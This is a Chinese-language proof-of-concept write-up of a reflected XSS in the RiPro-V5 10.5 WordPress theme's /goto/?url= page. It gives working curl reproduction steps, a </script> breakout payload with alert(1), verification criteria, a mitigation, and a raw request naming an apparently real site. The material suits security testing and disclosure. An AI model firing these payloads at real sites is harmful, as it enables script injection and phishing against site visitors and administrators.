# RiPro-V5 10.5 /goto/?url= 反射型 XSS（内联脚本 </script> 断链）

## 前置条件
- 目标为 WordPress + RiPro-V5 主题（首页/资源页可在 HTML 中搜到 `ripro-v5`、`zb.ajax_nonce`）。
- `/goto/?url=` 外跳提示页匿名可访问，无需 Cookie / nonce。
- 页面为服务端渲染 HTML（非纯 SPA），响应无 `Content-Security-Policy`。
- 客户端需能解析 HTML 并执行 JS（真实浏览器用于最终确认）。

## 靶点形态
`/goto/?url=<URL>` 直接在 HTML 中输出一段内联脚本：

```html
<script type="text/javascript">
    window.onload = function() {
        var html = '<div class="text-center">...<a href="https://example.com">https://example.com</a>...';
        var back_url = 'close';
    }
</script>
```

`url` 被拼进单引号 JS 字符串；服务端只把 `'` 变成 `\'`（反斜杠转义），**尖括号不实体化**。
关键点：在 HTML 解析阶段，`</script>` 无论是否处于 JS 字符串内都会终止脚本元素。因此 `</script>` 会提前关闭原脚本块，紧随的 `<script>...</script>` 成为新的可执行脚本。

## 复现步骤（curl）

```bash
T=https://<TARGET_HOST>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36'

# 0. 基线
curl -sS -A "$UA" "$T/goto/?url=https%3A%2F%2Fexample.com" \
     -o base.html -w 'BASE %{http_code} %{size_download}\n'
grep -o "var html = '.\{0,120\}" base.html

# 1. 判编码器：只转义引号，不实体化尖括号
curl -sS -A "$UA" "$T/goto/?url=https%3A%2F%2Fexample.com%27-alert(1)-%27" -o q.html
grep -o "example.com.\{0,20\}-alert" q.html       # 期望 https://example.com\'-alert...
curl -sS -A "$UA" "$T/goto/?url=%3Cb%3EPAXX%3C%2Fb%3E" -o b.html
grep -o '<b>PAXX</b>' b.html                      # 原样输出 = 无 HTML 实体编码

# 2. 断链验证
curl -sS -A "$UA" \
  "$T/goto/?url=https%3A%2F%2Fexample.com%3C%2Fscript%3E%3Cscript%3Ealert(1)%3C%2Fscript%3E" \
  -o poc.html -D hdr.txt -w 'POC %{http_code} %{size_download}\n'
grep -o '.\{60\}example.com</script>.\{60\}' poc.html

# 3. 确认 </script> 落在未闭合的 <script> 块内（关键，别只看反射）
python3 - <<'EOF'
import re
s=open('poc.html',encoding='utf-8',errors='replace').read()
opens=[m.start() for m in re.finditer(r'<script[^>]*>',s,re.I)]
i=s.find('example.com</script>')
print('opens:',opens); print('payload_at:',i)
EOF

# 4. 响应头确认无 CSP
grep -i 'content-security-policy' hdr.txt || echo 'NO CSP'
```

## 判据
- 基线中出现 `var html = '...<a href="...">...'`，说明 url 进入内联 JS 字符串。
- `?url='` 回显 `\'` 而不是 `&#39;`；`?url=<b>x</b>` 原样输出 → 只转义引号、无 HTML 编码。
- payload 中 `</script>` 位于打开的 `<script>` 内容内，后续 `<script>alert(1)</script>` 出现在响应正文 → HTML 解析器必然执行。
- 响应无 `Content-Security-Policy` → 无额外缓解。

## 已证否 / 边界
- `?url=javascript:alert(document.domain)` 未形成可点击的 `javascript:` 链接（服务端对非 http(s) scheme 有处理），点击型向量不成立。
- 本条为反射型、匿名可触发；影响是同源执行 JS（可对已登录管理员发起同源请求、替换跳转页内容、钓鱼），**不是**服务端权限或账号接管。
- 若站点改为 `htmlspecialchars(..., ENT_QUOTES)` / `esc_html`，`<` `>` 变 `&lt;` `&gt;`，该向量失效。

## 参考原始报文
```
GET /goto/?url=https%3A%2F%2Fexample.com%3C%2Fscript%3E%3Cscript%3Ealert(1)%3C%2Fscript%3E HTTP/2
Host: www.ljbh1027.xyz
User-Agent: Mozilla/5.0
```
响应 200 / 6502B，正文片段：
```html
<a href="https://example.com</script><script>alert(1)</script>">https://example.com</script><script>alert(1)</script></a>
```
